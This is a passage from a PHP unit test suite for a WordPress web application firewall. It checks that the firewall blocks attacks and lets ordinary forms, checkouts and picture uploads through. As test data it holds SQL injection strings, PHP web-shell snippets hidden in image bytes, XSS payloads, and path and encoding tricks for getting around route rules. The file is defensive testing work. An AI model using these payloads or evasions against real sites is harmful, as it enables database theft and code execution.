            foreach ([['meta' => ['file' => $path]], ['content' => 'x', 'template' => $path], ['content' => ['raw' => 'x', 'file' => $path]], ['meta' => ['content' => $path]], ['content' => [$path]], ['a' => ['content' => 'x'], 'b' => $path]] as $data) {
                self::assertTrue($json($data), (string) json_encode($data));
            }
            foreach (['comments', 'users/42', 'settings', 'plugins'] as $route) {
                self::assertTrue($json(['content' => $path], ['REQUEST_URI' => '/wp-json/wp/v2/' . $route]), $route);
            }
            self::assertTrue($json(['content' => $path], ['REQUEST_URI' => '/wp-json/shop/v1/import']));
            self::assertTrue($json(['content' => $path], ['REQUEST_URI' => '/wp-json/wp/v2/posts/12?rest_route=/shop/v1/import']));
            self::assertTrue($json(['content' => 'x'], ['REQUEST_URI' => '/wp-json/wp/v2/posts/12?file=' . $path]));
            self::assertTrue($json(['content' => 'x'], ['HTTP_REFERER' => 'https://example.test/' . $path]));
            self::assertTrue($form('post.php', ['page_template' => $path] + $classic));
            self::assertTrue($form('post.php', ['content' => ['x' => $path]] + $classic));
            self::assertTrue($form('post.php', ['_wpnonce' => 'wrong'] + $classic));
            self::assertTrue($form('post.php', ['action' => 'delete'] + $classic));
            self::assertTrue($form('admin-ajax.php', ['data' => ['other' => ['content' => $path]]] + $beat));
            self::assertTrue($form('admin-ajax.php', ['action' => 'my_plugin_load', 'content' => $path]));
            self::assertTrue($form('admin-ajax.php', $page('x', $path)));

            // The proof is complete or it does not count.
            self::assertTrue($json(['content' => $text], ['HTTP_X_WP_NONCE' => 'wrong']));
            self::assertTrue($json(['content' => $text], ['HTTP_ORIGIN' => 'https://other.test']));
            $GLOBALS['shieldx_test_cookie_user'] = 0;
            self::assertTrue($json(['content' => $text]));
            self::assertTrue($form('post.php', $classic));
        });
        $this->asEditor(['read' => true], $nonces, function () use ($json, $form, $text, $classic): void {
            self::assertTrue($json(['content' => $text]));
            self::assertTrue($form('post.php', $classic));
        });
    }

    /** Reads a request like WordPress does, with a given raw body. */
    private function requestWithRawBody(array $server, string $body, WafSettings $settings, array $post = []): array
    {
        $previous = [$_SERVER, $_POST];
        MinimalWafRawBodyStream::$body = $body;
        $_SERVER = $server + ['REQUEST_METHOD' => 'POST', 'CONTENT_LENGTH' => (string) strlen($body), 'HTTP_HOST' => 'example.test', 'REMOTE_ADDR' => '203.0.113.9', 'HTTP_COOKIE' => 'wp_session=t_1%7C%7C1',
            'QUERY_STRING' => (string) parse_url('http://h' . $server['REQUEST_URI'], PHP_URL_QUERY), 'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0', 'HTTP_ACCEPT' => 'application/json, */*'];
        $_POST = $post;
        // Load the classes first: only php://input is replaced.
        (new MinimalWaf(null, $settings))->evaluate(MinimalWaf::requestFromGlobals($settings, false));
        stream_wrapper_unregister('php');
        stream_wrapper_register('php', MinimalWafRawBodyStream::class);
        try {
            return MinimalWaf::requestFromGlobals($settings);
        } finally {
            stream_wrapper_restore('php');
            [$_SERVER, $_POST] = $previous;
        }
    }

    /**
     * Issue 1386: random bytes of a picture match attack patterns. Only a proved upload of a proved picture is not read as text.
     *
     * @runInSeparateProcess
     * @preserveGlobalState disabled
     */
    public function testIssue1386RawMediaUploadsAreReadAsPicturesOnlyWhenProved(): void
    {
        eval('function rest_get_url_prefix() { return "wp-json"; }
            function user_can($id, $cap) { return $cap === "upload_files" && (int) $id === 5; }
            function remove_filter($hook, $callback, $priority = 10) { unset($GLOBALS["shieldx_test_filter_callbacks"][$hook]); return true; }
            function __return_true() { return true; }
            function wp_validate_application_password($user) { return apply_filters("application_password_is_api_request", false) ? ($GLOBALS["shieldx_test_app_user"] ?? $user) : $user; }');
        $settings = new WafSettings(['mode' => 'enforce']);
        $waf = new MinimalWaf(null, $settings);
        $attack = "\n1' union select user_pass from wp_users where 1=1 -- ";
        $jpeg = "\xFF\xD8\xFF\xE0" . str_repeat("\x01\x9C", 40) . $attack . str_repeat("\xE1\x02", 40);
        $blocked = function (string $body, array $server = [], array $get = [], array $post = []) use ($settings, $waf): bool {
            $_GET = $get;
            $request = $this->requestWithRawBody($server + ['REQUEST_URI' => '/wp-json/wp/v2/media', 'CONTENT_TYPE' => 'image/jpeg'], $body, $settings, $post);
            self::assertFalse(isset($GLOBALS['shieldx_test_filter_callbacks']['application_password_is_api_request']));

            return $waf->evaluate($request)['action'] === 'block';
        };

        $GLOBALS['shieldx_test_current_user_id'] = 0;
        $GLOBALS['shieldx_test_app_user'] = 5;
        self::assertFalse($blocked($jpeg));
        self::assertFalse($blocked($jpeg, ['REQUEST_URI' => '/index.php/wp-json/wp/v2/media/']));
        self::assertFalse($blocked($jpeg, ['REQUEST_URI' => '/index.php?rest_route=/wp/v2/media'], ['rest_route' => '/wp/v2/media']));
        self::assertFalse($blocked("\x89PNG\r\n\x1A\n" . $attack, ['CONTENT_TYPE' => 'image/png']));
        self::assertFalse($blocked('RIFF' . "\x01\x02\x03\x04" . 'WEBPVP8 ' . $attack, ['CONTENT_TYPE' => 'image/webp']));

        // The file itself does not prove to be a plain picture.
        foreach ([
            'magic' => [$attack], 'other magic' => [$jpeg, ['CONTENT_TYPE' => 'image/png']], 'text type' => [$jpeg, ['CONTENT_TYPE' => 'text/plain']],
            'svg type' => ['<svg>' . $attack . '</svg>', ['CONTENT_TYPE' => 'image/svg+xml']], 'php' => [$jpeg . '<?php system($_GET["c"]);'], 'PHP' => [$jpeg . '<?PHP system(1);'],
            'echo tag' => [$jpeg . '<?=`$_GET[0]`?>'], 'short tag' => [$jpeg . '<? system($_GET[0]);'], 'script' => [$jpeg . '<script>alert(1)</script>'], 'svg' => [$jpeg . '<svg onload=alert(1)>'],
            'phar' => [$jpeg . '__HALT_COMPILER();'], 'php far behind' => [$jpeg . str_repeat("\x02", 1048576 - strlen($jpeg) - 3) . '<?php system($_GET["c"]);'],
            // The request does not go to the media address.
            'other route' => [$jpeg, ['REQUEST_URI' => '/wp-json/wp/v2/posts']], 'sub route' => [$jpeg, ['REQUEST_URI' => '/wp-json/wp/v2/media/7']], 'home' => [$jpeg, ['REQUEST_URI' => '/']],
            'route in query' => [$jpeg, ['REQUEST_URI' => '/wp-json/wp/v2/media?rest_route=/wp/v2/posts'], ['rest_route' => '/wp/v2/posts']],
            'method in query' => [$jpeg, ['REQUEST_URI' => '/wp-json/wp/v2/media?_method=PUT'], ['_method' => 'PUT']],
            'method header' => [$jpeg, ['HTTP_X_HTTP_METHOD_OVERRIDE' => 'PUT']], 'put' => [$jpeg, ['REQUEST_METHOD' => 'PUT']],
            'attack in query' => [$jpeg, ['REQUEST_URI' => '/wp-json/wp/v2/media?x=' . rawurlencode(trim($attack))], ['x' => trim($attack)]],
            'attack in header' => [$jpeg, ['HTTP_X_TEST' => '<script>alert(1)</script>']],
        ] as $name => $case) {
            self::assertTrue($blocked(...$case), $name);
        }

        // Nobody proved who is asking.
        foreach ([0, 9, null] as $user) {
            $GLOBALS['shieldx_test_app_user'] = $user;
            self::assertTrue($blocked($jpeg), (string) json_encode($user));
        }
        $GLOBALS['shieldx_test_current_user_id'] = 5;
        self::assertTrue($blocked($jpeg));
        $GLOBALS['shieldx_test_valid_nonces'] = ['wp_rest' => 'good'];
        self::assertTrue($blocked($jpeg, ['HTTP_X_WP_NONCE' => 'bad']));
        self::assertFalse($blocked($jpeg, ['HTTP_X_WP_NONCE' => 'good']));
        $GLOBALS['shieldx_test_current_user_id'] = 9;
        self::assertTrue($blocked($jpeg, ['HTTP_X_WP_NONCE' => 'good']));
    }

    /** Issue 1341: an ordinary form or checkout that needs several decoded copies stays within the check limit. */
    public function testIssue1341AdLinkFormsAndCheckoutsStayWithinTheCheckLimit(): void
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $type = 'application/x-www-form-urlencoded';
        $quote = ['your-name' => 'Anna', 'message' => "Hello,\nPlease send a quote for 20 chairs.\nCall me on +44 20 7946 0958.\nThanks"];
        $order = ['billing_first_name' => 'Anna', 'billing_phone' => '+44 20 7946 0958', 'billing_email' => 'a@b.test', 'order_comments' => "Ring the bell\nThanks", 'payment_method' => 'stripe',
            '_wp_http_referer' => '/?wc-ajax=update_order_review', 'woocommerce-process-checkout-nonce' => 'abcdef1234'];
        $cases = ['ad link' => ['/get-a-quote/?utm_source=google&utm_medium=cpc', $quote]];
        foreach (['https://shop.test/?utm_campaign=Spring%2BSale', 'https://news.test/r?u=https%3A%2F%2Fshop.test%2F%3Fc%3Da%2520b'] as $source) {
            $cases[$source] = ['/?wc-ajax=checkout', $order + ['wc_order_attribution_session_entry' => $source]];
        }
        foreach ($cases as $name => [$uri, $fields]) {
            $result = (new MinimalWaf(null, $settings))->evaluate($this->requestWithRawBody(['REQUEST_URI' => $uri, 'CONTENT_TYPE' => $type], http_build_query($fields), $settings, $fields));
            self::assertFalse($result['budget_exhausted'], $name);
            self::assertSame([], $result['rules'], $name);
            self::assertSame('log', $result['action'], $name);
        }
    }

    /** Issue 1341: a hostile body with many copies gets no more than four shares, and exhaustion still blocks. */
    public function testIssue1341CheckLimitStillBoundsHostileRequests(): void
    {
        $body = 'a=%252525252b+&amp;lt;\\u0041 /* x */ -- y ';
        foreach (['first plain text value', 'second plain text here', 'third plain text value!', 'fourth plain text value', 'fifth plain text value'] as $text) {
            $body .= base64_encode($text) . ' ';
        }
        $result = (new MinimalWaf([[
            'id' => 'SX-WAF-TEST-BUDGET', 'name' => 'Budget probe', 'category' => 'test', 'severity' => 'low', 'fields' => ['body'],
            'patterns' => array_fill(0, 510, '~\\Anever-match\\z~'), 'score' => 0, 'action' => 'log',
        ]], new WafSettings(['mode' => 'enforce'])))->evaluate(['uri' => '/', 'method' => 'POST', 'body' => $body]);
        self::assertTrue($result['budget_exhausted']);
        self::assertSame('block', $result['action']);
        self::assertGreaterThan(512, $result['pattern_evaluations']);
        self::assertLessThanOrEqual(2048, $result['pattern_evaluations']);
    }

    /** Issue 1350: the saved size limit also applies to JSON and to forms on unknown pages. */
    public function testIssue1350RaisedBodyLimitAppliesToEveryRawBody(): void
    {
        $settings = new WafSettings(['mode' => 'enforce', 'max_body_inspection_bytes' => 131072]);
        $text = str_repeat('Ordinary words in a long page. ', 1700);
        foreach ([['/wp-json/x/v1/y', 'application/json', (string) json_encode(['content' => $text])], ['/quote/', 'application/x-www-form-urlencoded', http_build_query(['content' => $text])]] as [$uri, $type, $body]) {
            $server = ['REQUEST_URI' => $uri, 'CONTENT_TYPE' => $type];
            $request = $this->requestWithRawBody($server, $body, $settings);
            self::assertSame($body, $request['body']);
            self::assertFalse($request['body_truncated']);
            self::assertSame([], (new MinimalWaf(null, $settings))->evaluate($request)['rules'], $type);

            $attack = $this->requestWithRawBody($server, substr($body, 0, -2) . rawurlencode(' <?php system(1)') . substr($body, -2), $settings);
            self::assertContains('SX-WAF-CRS-017', (new MinimalWaf(null, $settings))->evaluate($attack)['blocking_rules'], $type);

            // Control: the default limit and the raised limit still stop longer bodies.
            self::assertTrue($this->requestWithRawBody($server, $body, new WafSettings(['mode' => 'enforce']))['body_truncated']);
            self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, (new MinimalWaf(null, $settings))->evaluate($this->requestWithRawBody($server, str_repeat($body, 4), $settings))['blocking_rules']);
        }
    }

    /** Issue 1346: JSON line breaks and tabs separate SQL words, and UNION DISTINCT is a UNION. */
    public function testIssue1346SqlWordsSeparatedInJsonAndUnionDistinctAreRecognized(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ([
            "0 union\nselect user_pass from wp_users", "0 union\r\nselect 1", "0 union\tselect\tuser_pass\tfrom\twp_users", "0 union\x0cselect 1", "0 union\x0bselect 1", "1 and\n1=1",
            '0 union distinct select 1,user_pass from wp_users', '0 union distinctrow select 1', '0 union distinct(select 1)', '0 union/**/distinct/**/select 1',
        ] as $attack) {
            foreach ($this->requestForms($attack) as $form => $request) {
                self::assertContains('SX-WAF-CRS-001', $waf->evaluate($request)['blocking_rules'], $form . ': ' . $attack);
            }
        }
        foreach (['1;\\u0020#x\\ndelete\\u0020from\\u0020users', '1;\\u0020#x\\ndrop\\u0020table wp_users'] as $attack) {
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/x', '{"m":"' . $attack . '"}', [], ['content_type' => 'application/json']), $attack);
        }
        self::assertContains('SX-WAF-CRS-005', $this->enforcedRules('/x', '{"url":"http:\/\/127.0.0.1\/x"}', [], ['content_type' => 'application/json']));
        foreach (["Notes\nTo: all\nCc: bob@example.test", "Event\r\nLocation: https://example.test/map", "User-agent: *\nX-Frame-Options: DENY\nContent-Type: text/html", "Dear team,\nThe union\nof distinct groups\tselects a leader.", "C:\\new\\files\\report and\\more", "Phone: 1\nCity: Oslo",
            "Name: Ann;\nID: 5521", "I want:\nCSS course;\nPHP course;\nPython course", "My computer:\nsystem = Windows 11", "Thank you for the update\n--\nAnn Smith", "We sell pens and\n# Notes for the team", "Shop\nonsale = yes",
            "Please call me on 020 7946 0958\nor by email.\n--\nAnn", "My order number is 10452\nand it is late.\n--\nSent from my phone", "The price is 20 (net)\nand we want 5.\n--\nAnn", "I like \"Blue Room\"\nand want to book it.\n--\nAnn"] as $text) {
            self::assertSame([], $this->enforcedRules('/x', (string) json_encode(['m' => $text]), [], ['content_type' => 'application/json']), $text);
        }
    }

    /** Issue 1344: WordPress uses "_method" in the address or the X-HTTP-Method-Override header as the method of a REST request. */
    public function testIssue1344MethodOverrideIsChecked(): void
    {
        $check = static function (string $patched, string $method, string $query = '', array $headers = []): bool {
            $waf = new MinimalWaf([[
                'id' => 'SX-VP-TEST.001', 'category' => 'virtual_patch', 'severity' => 'high', 'score' => 100, 'fields' => ['query_string'], 'patterns' => ['~evil_value~'],
                'methods' => [$patched], 'path_prefixes' => ['/wp-json/foo/v1/'], 'action' => 'block',
            ]], new WafSettings(['mode' => 'enforce']));
            $query = 'a=evil_value' . $query;

            return $waf->evaluate(['uri' => '/wp-json/foo/v1/x?' . $query, 'path' => '/wp-json/foo/v1/x', 'query_string' => $query, 'method' => $method, 'headers' => $headers])['action'] === 'block';
        };
        self::assertTrue($check('POST', 'POST'));
        self::assertTrue($check('POST', 'GET', '&_method=POST'));
        self::assertTrue($check('POST', 'GET', '&_method=post'));
        self::assertTrue($check('POST', 'GET', '&%5Fmethod=POST'));
        self::assertTrue($check('DELETE', 'POST', '', ['x-http-method-override' => 'DELETE']));
        self::assertTrue($check('GET', 'GET', '&_method=PUT'), 'the real method still counts');
        self::assertTrue($check('GET', 'HEAD'));

        self::assertFalse($check('POST', 'GET'));
        self::assertFalse($check('POST', 'GET', '&method=POST'));
        self::assertFalse($check('POST', 'GET', '&_method[]=POST'));
        self::assertFalse($check('POST', 'GET', '', ['x-other' => 'POST']));
    }

    /** Issue 1344: every spelling that opens the same page gets the same firewall rule and virtual patch. */
    public function testIssue1344OtherSpellingsOfTheSameAddressAreChecked(): void
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $patch = static function (string $prefix) use ($settings): MinimalWaf {
            return new MinimalWaf([[
                'id' => 'SX-VP-TEST.001', 'category' => 'virtual_patch', 'severity' => 'high', 'score' => 100, 'fields' => ['body'], 'patterns' => ['~evil_value~'],
                'methods' => ['POST'], 'path_prefixes' => [$prefix], 'action' => 'block',
            ]], $settings);
        };
        $send = static function (MinimalWaf $waf, string $uri, string $body, array $extra = []): array {
            return $waf->evaluate($extra + [
                'uri' => $uri, 'path' => (string) (parse_url($uri, PHP_URL_PATH) ?: '/'), 'query_string' => explode('?', $uri, 2)[1] ?? '', 'method' => 'POST',
                'user_agent' => 'Mozilla/5.0', 'content_type' => 'application/x-www-form-urlencoded', 'body' => $body,
            ])['rules'];
        };
        $waf = new MinimalWaf(null, $settings);
        $ajax = $patch('/wp-admin/admin-ajax.php');
        $rest = $patch('/wp-json/foo/v1/');
        $home = $GLOBALS['shieldx_test_home_url'] ?? null;
        try {
            foreach ([
                '/wp-admin/admin-ajax.php', '//wp-admin/admin-ajax.php', '/wp-admin//admin-ajax.php', '/wp-admin/./admin-ajax.php', '/wp-admin/x/../admin-ajax.php', '/wp-admin/%61dmin-ajax.php',
                '/wp-admin/%2561dmin-ajax.php', '/wp-admin%2Fadmin-ajax.php', '/wp-admin/admin-ajax.php/', '/wp-admin/admin-ajax.php/x', '/wp-admin/admin-ajax.php/x.php', '/WP-Admin/Admin-Ajax.php',
                // The server decodes once. It runs admin-ajax.php and passes the rest, such as "/%2e%2e" or "/\\..", to it.
                '/wp-admin/admin-ajax.php/%5c..', '//wp-admin/admin-ajax.php/%5c..', '/wp-admin/admin-ajax.php/%252e%252e', '//wp-admin/admin-ajax.php/%252e%252e/%252e%252e/x', '/wp-admin/admin-ajax.php/..\\..\\x',
                '/wp-admin/admin-ajax.php/a%252f..%252f..', '/x.php/../wp-admin/admin-ajax.php/%5c..', '/wp-admin/admin-ajax.php/..', '/wp-admin/admin-ajax.php/%0ax',
                'https://example.test/wp-admin/admin-ajax.php?x=1', '/wp-admin/admin-ajax.php?u=/a/../b', '/wp-admin\\admin-ajax.php',
            ] as $uri) {
                self::assertContains('SX-WAF-WP-007', $send($waf, $uri, 'role=administrator'), $uri);
                self::assertContains('SX-WAF-WP-008', $send($waf, $uri, 'option_name=users_can_register'), $uri);
                self::assertContains('SX-VP-TEST.001', $send($ajax, $uri, 'a=evil_value'), $uri);
            }
            foreach ([
                '/wp-json/foo/v1/x', '//wp-json/foo/v1/x', '/wp-json//foo/v1/x', '/index.php/wp-json/foo/v1/x', '/WP-JSON/Foo/V1/x', '/?rest_route=/foo/v1/x', '/any-page/?a=1&rest_route=%2Ffoo%2Fv1%2Fx',
                '/?rest_route=//foo/v1/x', '/?rest%5Froute=/foo/v1/x', '/?rest.route=/foo/v1/x', '/index.php?rest_route=/foo/v1/x', '/?rest_route=/safe&rest_route=/foo/v1/x',
            ] as $uri) {
                self::assertContains('SX-VP-TEST.001', $send($rest, $uri, 'a=evil_value'), $uri);
            }
            // WordPress does not resolve ".." in a route: it can be the value of a route parameter.
            $value = $patch('/wp-json/foo/v1/get');
            foreach ([
                '/?rest_route=/foo/v1/get/..', '/?rest_route=/foo/v1/get/%252e%252e', '/?rest_route=/foo/v1/get/..%5c..%5c..', '/index.php/wp-json/foo/v1/get/%252e%252e', '/index.php/wp-json/foo/v1/get/..\\..\\..',
                '/wp-json/foo/v1/get/..', '/wp-json/foo/v1/get/%2e%2e', '//wp-json/foo/v1/get/%5c..',
            ] as $uri) {
                self::assertContains('SX-VP-TEST.001', $send($value, $uri, 'a=evil_value'), $uri);
            }
            self::assertContains('SX-VP-TEST.001', $send($rest, '/', 'a=evil_value&rest_route=/foo/v1/x'));
            self::assertContains('SX-VP-TEST.001', $send($rest, '/', "a=evil_value\nrest_route=/foo/v1/x", ['posted_rest_route' => '/foo/v1/x', 'content_type' => 'multipart/form-data', 'body_is_inspection_text' => true]));
            $posted = $this->requestWithRawBody(['REQUEST_URI' => '/', 'CONTENT_TYPE' => 'multipart/form-data; boundary=x'], '', $settings, ['a' => 'evil_value', 'rest_route' => '/foo/v1/x']);
            self::assertContains('SX-VP-TEST.001', $rest->evaluate($posted)['rules']);

            // Ordinary requests to other pages keep their own path.
            foreach (['/', '/contact/', '/wp-admin/admin-post.php', '/docs/wp-admin/admin-ajax.php', '/?page=/wp-admin/admin-ajax.php'] as $uri) {
                self::assertSame([], $send($ajax, $uri, 'a=evil_value'), $uri);
                self::assertNotContains('SX-WAF-WP-007', $send($waf, $uri, 'role=administrator'), $uri);
            }
            foreach (['/', '/wp-json/foo/v10/x', '/wp-json/bar/v1/x', '/foo/v1/x', '/?rest_route=/bar/v1', '/?route=/foo/v1/x', '/?rest_route[]=/foo/v1/x', '/blog/wp-json/foo/v1/x'] as $uri) {
                self::assertSame([], $send($rest, $uri, 'a=evil_value'), $uri);
            }

            $GLOBALS['shieldx_test_home_url'] = 'https://example.test/blog';
            foreach (['/blog/index.php/wp-json/foo/v1/x/%252e%252e/%252e%252e', '/blog/wp-json/foo/v1/x', '/blog//wp-json/foo/v1/x', '/%62log/index.php/wp-json/foo/v1/x', '/blog/?rest_route=/foo/v1/x'] as $uri) {
                self::assertContains('SX-VP-TEST.001', $send($rest, $uri, 'a=evil_value'), $uri);
            }
            self::assertContains('SX-VP-TEST.001', $send($ajax, '/blog/wp-admin/admin-ajax.php', 'a=evil_value'));
            self::assertContains('SX-WAF-WP-007', $send($waf, '/blog/wp-admin/%61dmin-ajax.php', 'role=administrator'));
            self::assertSame([], $send($rest, '/blogs/wp-json/foo/v1/x', 'a=evil_value'));
        } finally {
            if ($home === null) {
                unset($GLOBALS['shieldx_test_home_url']);
            } else {
                $GLOBALS['shieldx_test_home_url'] = $home;
            }
        }
    }

    /** Issue 1440: a virtual patch also protects the file when the address does not show it. */
    public function testIssue1440VirtualPatchUsesTheFileThatRuns(): void
    {
        $waf = new MinimalWaf([[
            'id' => 'SX-VP-TEST.001', 'category' => 'virtual_patch', 'severity' => 'high', 'score' => 100, 'fields' => ['body'], 'patterns' => ['~evil_value~'],
            'methods' => ['POST'], 'path_prefixes' => ['/wp-content/plugins/foo/api.php'], 'action' => 'block',
        ]], new WafSettings(['mode' => 'enforce']));
        $request = ['uri' => '/short', 'path' => '/short', 'method' => 'POST', 'body' => 'evil_value'];
        self::assertSame('block', $waf->evaluate($request + ['script' => '/wp-content/plugins/foo/api.php'])['action']);
        self::assertNotSame('block', $waf->evaluate($request + ['script' => '/index.php'])['action']);

        $server = $_SERVER;
        try {
            $_SERVER['SCRIPT_NAME'] = '/wp-content/plugins/foo/api.php';
            self::assertSame('/wp-content/plugins/foo/api.php', MinimalWaf::requestFromGlobals(null, false)['script']);
        } finally {
            $_SERVER = $server;
        }
    }
}

/** Serves a given text as php://input. */
final class MinimalWafRawBodyStream
{
    /** @var string */
    public static $body = '';
    /** @var resource|null */
    public $context;
    /** @var int */
    private $position = 0;

    public function stream_open(string $path): bool
    {
        return $path === 'php://input';
    }

    public function stream_read(int $count): string
    {
        $part = (string) substr(self::$body, $this->position, $count);
        $this->position += strlen($part);

        return $part;
    }

    public function stream_eof(): bool
    {
        return $this->position >= strlen(self::$body);
    }

    /** @return array<string,mixed> */
    public function stream_stat(): array
    {
        return [];
    }

}
